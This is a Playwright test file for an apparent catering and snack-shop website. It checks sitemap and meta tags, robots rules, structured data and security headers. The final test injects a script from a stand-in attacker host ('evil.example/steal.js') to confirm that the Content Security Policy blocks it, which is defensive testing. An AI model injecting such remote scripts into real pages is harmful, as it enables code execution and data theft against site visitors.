import { expect, test } from "@playwright/test";

/** One run is enough: nothing here depends on the size of the screen. */
test.skip(({ isMobile }) => isMobile, "Same on every screen");

interface Thing {
  "@type": string;
  [key: string]: unknown;
}
const structuredData = (html: string) => [...html.matchAll(/<script type="application\/ld\+json">(.*?)<\/script>/g)].map(([, json]) => JSON.parse(json!) as Thing);
const meta = (html: string, name: string) => new RegExp(`<meta (?:name|property)="${name}" content="([^"]*)"`).exec(html)?.[1];

test("every page in the sitemap can be found and shared", async ({ request }) => {
  const sitemap = await (await request.get("/sitemap.xml")).text();
  const addresses = [...sitemap.matchAll(/<loc>([^<]*)<\/loc>/g)].map(([, address]) => address!);
  expect(addresses.length).toBeGreaterThan(12);
  const titles = new Set<string>();
  const descriptions = new Set<string>();
  for (const address of addresses) {
    const response = await request.get(address);
    expect(response.status(), address).toBe(200);
    const html = await response.text();
    const title = /<title>([^<]*)<\/title>/.exec(html)?.[1] ?? "";
    expect(titles.has(title), `${address} has the title of another page: ${title}`).toBe(false);
    titles.add(title);
    const description = meta(html, "description") ?? "";
    expect(description, address).toBeTruthy();
    expect(descriptions.has(description), `${address} has the description of another page`).toBe(false);
    descriptions.add(description);
    // Crawlers that do not run scripts read the head only.
    const head = html.slice(0, html.indexOf("</head>"));
    for (const name of ["description", "og:title", "og:description", "og:url", "og:image", "twitter:card", "twitter:title"]) expect(meta(head, name), `${address} ${name}`).toBeTruthy();
    expect(meta(html, "robots"), address).toBe("index, follow");
    expect(html, address).toContain(`rel="canonical" href="${address.replace(/\/$/, "")}"`);
    expect((await request.get(meta(html, "og:image")!)).status(), address).toBe(200);
    expect(html.match(/<h1/g), address).toHaveLength(1);
    expect(html, address).not.toMatch(/<img(?![^>]* alt=)/);
  }
  expect(sitemap).not.toMatch(/admin|\/cart|checkout|profile|login|my-|catering\/book/);
});

test("private pages stay out of search results", async ({ request }) => {
  for (const path of ["/catering/book", "/catering/bagara-special/customise", "/cart", "/checkout", "/login", "/profile", "/my-orders", "/my-bookings", "/admin/login", "/admin/dashboard"]) {
    expect(meta(await (await request.get(path)).text(), "robots"), path).toContain("noindex");
  }
});

test("robots.txt opens the public pages and closes what is private", async ({ request }) => {
  const rules = await (await request.get("/robots.txt")).text();
  expect([...rules.matchAll(/^Disallow: (.*)$/gm)].map(([, path]) => path)).toEqual(["/admin", "/api/", "/checkout", "/my-bookings/", "/my-orders/"]);
  expect(rules).toMatch(/^Allow: \/$/m);
  expect(rules).toMatch(/^Sitemap: http.*\/sitemap\.xml$/m);
});

test("pages carry their content without scripts, under headings in order", async ({ request }) => {
  const sitemap = await (await request.get("/sitemap.xml")).text();
  for (const [, address] of sitemap.matchAll(/<loc>([^<]*)<\/loc>/g)) {
    const html = (await (await request.get(address!)).text()).replace(/<script[\s\S]*?<\/script>/g, "");
    const levels = [...html.matchAll(/<h([1-6])/g)].map(([, level]) => Number(level));
    expect(levels[0], address).toBe(1);
    levels.forEach((level, i) => expect(level - (levels[i - 1] ?? 0), `${address}: heading ${i + 1}`).toBeLessThanOrEqual(1));
  }
  const menu = await (await request.get("/catering/bagara-special")).text();
  for (const text of ["Bagara Special", "What is served", "Tomato Pappu", "per person"]) expect(menu).toContain(text);
});

test("search engines are told about the business, the menus and the snacks", async ({ request }) => {
  const read = async (path: string) => structuredData(await (await request.get(path)).text());
  const [business, website] = await read("/");
  expect(website).toMatchObject({ "@type": "WebSite", name: business!.name });
  expect(business).toMatchObject({ "@type": "FoodEstablishment", name: expect.any(String) });
  expect(Object.values(business!)).not.toContain(null);
  // Nobody has given these: they would be invented.
  for (const claim of ["aggregateRating", "review", "openingHours", "geo", "priceRange"]) expect(business).not.toHaveProperty(claim);
  const about = await read("/catering/bagara-special");
  expect(about.find((thing) => thing["@type"] === "BreadcrumbList")?.itemListElement).toHaveLength(3);
  expect(about.find((thing) => thing["@type"] === "Service")).toMatchObject({ name: "Bagara Special", provider: { "@id": business!["@id"] }, offers: { priceCurrency: "INR" } });
  expect((await read("/catering")).map((thing) => thing["@type"]).sort()).toEqual(["BreadcrumbList", "ItemList"]);

  const sitemap = await (await request.get("/sitemap.xml")).text();
  const snack = /<loc>[^<]*(\/snacks\/[^<]+)<\/loc>/.exec(sitemap)?.[1];
  test.skip(!snack, "No snack is on sale");
  const things = await read(snack!);
  expect(things.map((thing) => thing["@type"]).sort()).toEqual(["BreadcrumbList", "Product"]);
  const offers = things.find((thing) => thing["@type"] === "Product")!.offers as Thing[];
  for (const offer of offers) expect(offer).toMatchObject({ priceCurrency: "INR", price: expect.stringMatching(/^\d+\.\d\d$/) });
});

test("the site keeps to its own security policy", async ({ page }) => {
  await page.addInitScript(() => {
    document.addEventListener("securitypolicyviolation", (event) => console.error(`policy: ${event.violatedDirective} ${event.blockedURI}`));
  });
  const violations: string[] = [];
  page.on("console", (message) => message.text().startsWith("policy:") && violations.push(`${page.url()} ${message.text()}`));
  for (const path of ["/", "/catering/book", "/snacks", "/cart", "/login", "/contact", "/admin/login"]) await page.goto(path, { waitUntil: "networkidle" });
  expect(violations).toEqual([]);
});

test("a page runs nothing from other websites, and cannot be framed", async ({ page }) => {
  const response = await page.goto("/");
  const headers = response!.headers();
  expect(headers["x-powered-by"]).toBeUndefined();
  expect(headers["content-security-policy"]).toContain("frame-ancestors 'none'");
  const blocked = page.waitForEvent("console", (message) => message.text().includes("Content Security Policy"));
  await page.evaluate(() => {
    const script = document.createElement("script");
    script.src = "https://evil.example/steal.js";
    document.head.append(script);
  });
  await blocked;
});
